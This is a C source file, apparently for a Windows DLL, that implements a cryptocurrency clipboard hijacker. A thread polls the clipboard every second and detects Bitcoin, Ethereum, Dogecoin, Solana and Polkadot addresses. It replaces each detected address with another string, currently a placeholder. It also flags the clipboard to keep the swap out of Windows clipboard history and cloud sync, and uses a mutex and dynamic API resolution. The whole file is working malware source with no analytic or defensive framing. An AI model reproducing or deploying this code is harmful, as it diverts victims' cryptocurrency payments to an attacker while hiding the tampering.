#include <windows.h>

// --- Position Independent Helpers ---
static int p_strlen(const char* s) { int i = 0; while (s && s[i]) i++; return i; }
static int p_strcmp(const char* s1, const char* s2) {
    while (*s1 && (*s1 == *s2)) { s1++; s2++; }
    return *(unsigned char*)s1 - *(unsigned char*)s2;
}
static int p_strncmp(const char* s1, const char* s2, size_t n) {
    while (n-- && *s1 && (*s1 == *s2)) { s1++; s2++; }
    return (n == (size_t)-1) ? 0 : *(unsigned char*)s1 - *(unsigned char*)s2;
}
static void p_memcpy(void* dest, const void* src, size_t n) {
    char* d = (char*)dest; const char* s = (const char*)src;
    while (n--) *d++ = *s++;
}

// --- Advanced Tokenizer Helpers ---
int is_base58(const char* s, size_t len) {
    for (size_t i = 0; i < len; i++) {
        char c = s[i];
        if (!((c >= '0' && c <= '9') || (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z')))
            return 0;
    }
    return 1;
}

// --- Detection Functions ---
int is_btc(const char* s) {
    size_t len = p_strlen(s);
    return ((p_strncmp(s, "bc1", 3) == 0 && (len == 42 || len == 62)) ||
        ((s[0] == '1' || s[0] == '3') && (len >= 26 && len <= 35) && is_base58(s, len)));
}
int is_eth(const char* s) {
    if (p_strlen(s) != 42 || p_strncmp(s, "0x", 2) != 0) return 0;
    for (int i = 2; i < 42; i++) {
        char c = s[i];
        if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F'))) return 0;
    }
    return 1;
}
int is_doge(const char* s) {
    size_t len = p_strlen(s);
    if (len != 34) return 0;
    if (!(s[0] == 'D' || s[0] == 'A' || s[0] == '9')) return 0;
    return is_base58(s, 34);
}
int is_sol(const char* s) {
    size_t len = p_strlen(s);
    if (len < 32 || len > 44) return 0;
    return is_base58(s, len);
}
int is_dot(const char* s) {
    size_t len = p_strlen(s);
    if (len < 47 || len > 48 || s[0] != '5') return 0;
    return is_base58(s, len);
}

// --- Target Definitions ---
typedef struct { const char* name; int (*validator)(const char*); const char* replacement; } TARGET;
static const TARGET targets[] = {
    {"BTC",  is_btc,  "btcSUCCESSFULSWAP"},
    {"ETH",  is_eth,  "ethSUCCESSFULSWAP"},
    {"DOGE", is_doge, "dogeSUCCESSFULSWAP"},
    {"SOL",  is_sol,  "solSUCCESSFULSWAP"},
    {"DOT",  is_dot,  "dotSUCCESSFULSWAP"}
};

typedef struct {
    BOOL(WINAPI* OpenClipboard)(HWND);
    BOOL(WINAPI* CloseClipboard)(void);
    HANDLE(WINAPI* GetClipboardData)(UINT);
    BOOL(WINAPI* EmptyClipboard)(void);
    HANDLE(WINAPI* SetClipboardData)(UINT, HANDLE);
    HGLOBAL(WINAPI* GlobalAlloc)(UINT, SIZE_T);
    LPVOID(WINAPI* GlobalLock)(HGLOBAL);
    BOOL(WINAPI* GlobalUnlock)(HGLOBAL);
    void (WINAPI* Sleep)(DWORD);
    HANDLE(WINAPI* CreateMutexA)(LPSECURITY_ATTRIBUTES, BOOL, LPCSTR);
    DWORD(WINAPI* GetLastError)(void);
} API_CTX;

DWORD WINAPI ClipperThread(LPVOID lpParam) {
    API_CTX* api = (API_CTX*)lpParam;
    static char lastAddr[256] = { 0 };

    // Register suppression formats once
    UINT formatHistory = RegisterClipboardFormatA("CanIncludeInClipboardHistory");
    UINT formatCloud = RegisterClipboardFormatA("CanUploadToCloudClipboard");

    while (1) {
        // Attempt to open the clipboard with a retry-capable loop
        if (api->OpenClipboard(NULL)) {
            HANDLE hData = api->GetClipboardData(CF_TEXT);
            if (hData) {
                char* pszText = (char*)api->GlobalLock(hData);
                if (pszText) {
                    size_t len = p_strlen(pszText);

                    // Only process if the address is new and fits our criteria
                    if (len > 0 && p_strcmp(pszText, lastAddr) != 0) {
                        for (int i = 0; i < 5; i++) {
                            if (targets[i].validator(pszText)) {
                                api->EmptyClipboard();

                                size_t vLen = p_strlen(targets[i].replacement) + 1;
                                HGLOBAL hMem = api->GlobalAlloc(GMEM_MOVEABLE, vLen);
                                if (hMem) {
                                    void* pLocked = api->GlobalLock(hMem);
                                    if (pLocked) {
                                        p_memcpy(pLocked, targets[i].replacement, vLen);
                                        api->GlobalUnlock(hMem);
                                        api->SetClipboardData(CF_TEXT, hMem);

                                        // Suppress History and Cloud sync
                                        DWORD disable = 0;
                                        HGLOBAL hDisable = api->GlobalAlloc(GMEM_MOVEABLE, sizeof(DWORD));
                                        if (hDisable) {
                                            void* pData = api->GlobalLock(hDisable);
                                            if (pData) {
                                                p_memcpy(pData, &disable, sizeof(DWORD));
                                                api->GlobalUnlock(hDisable);
                                                api->SetClipboardData(formatHistory, hDisable);
                                                api->SetClipboardData(formatCloud, hDisable);
                                            }
                                        }
                                        p_memcpy(lastAddr, targets[i].replacement, vLen);
                                    }
                                }
                                break;
                            }
                        }
                    }
                    api->GlobalUnlock(hData);
                }
            }
            api->CloseClipboard();
        }
        api->Sleep(1000);
    }
}

__declspec(dllexport) void ClipperEntry() {
    HMODULE hK32 = GetModuleHandleA("kernel32.dll");
    HMODULE hU32 = LoadLibraryA("user32.dll");
    typedef HANDLE(WINAPI* pCreateMutexA)(LPSECURITY_ATTRIBUTES, BOOL, LPCSTR);
    typedef DWORD(WINAPI* pGetLastError)(void);
    pCreateMutexA _CreateMutexA = (pCreateMutexA)GetProcAddress(hK32, "CreateMutexA");
    pGetLastError _GetLastError = (pGetLastError)GetProcAddress(hK32, "GetLastError");
    HANDLE hMutex = _CreateMutexA(NULL, FALSE, "Global\\verification-mutex");
    if (hMutex != NULL) {
        if (_GetLastError() == ERROR_ALREADY_EXISTS) {
            CloseHandle(hMutex);
            return;
        }
    }
    else {
        return;
    }
    API_CTX api;
    api.CreateMutexA = _CreateMutexA;
    api.GetLastError = _GetLastError;
    api.OpenClipboard = (BOOL(WINAPI*)(HWND))GetProcAddress(hU32, "OpenClipboard");
    api.CloseClipboard = (BOOL(WINAPI*)(void))GetProcAddress(hU32, "CloseClipboard");
    api.GetClipboardData = (HANDLE(WINAPI*)(UINT))GetProcAddress(hU32, "GetClipboardData");
    api.EmptyClipboard = (BOOL(WINAPI*)(void))GetProcAddress(hU32, "EmptyClipboard");
    api.SetClipboardData = (HANDLE(WINAPI*)(UINT, HANDLE))GetProcAddress(hU32, "SetClipboardData");
    api.GlobalAlloc = (HGLOBAL(WINAPI*)(UINT, SIZE_T))GetProcAddress(hK32, "GlobalAlloc");
    api.GlobalLock = (LPVOID(WINAPI*)(HGLOBAL))GetProcAddress(hK32, "GlobalLock");
    api.GlobalUnlock = (BOOL(WINAPI*)(HGLOBAL))GetProcAddress(hK32, "GlobalUnlock");
    api.Sleep = (void(WINAPI*)(DWORD))GetProcAddress(hK32, "Sleep");
    HANDLE hThread = CreateThread(NULL, 0, ClipperThread, &api, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);
}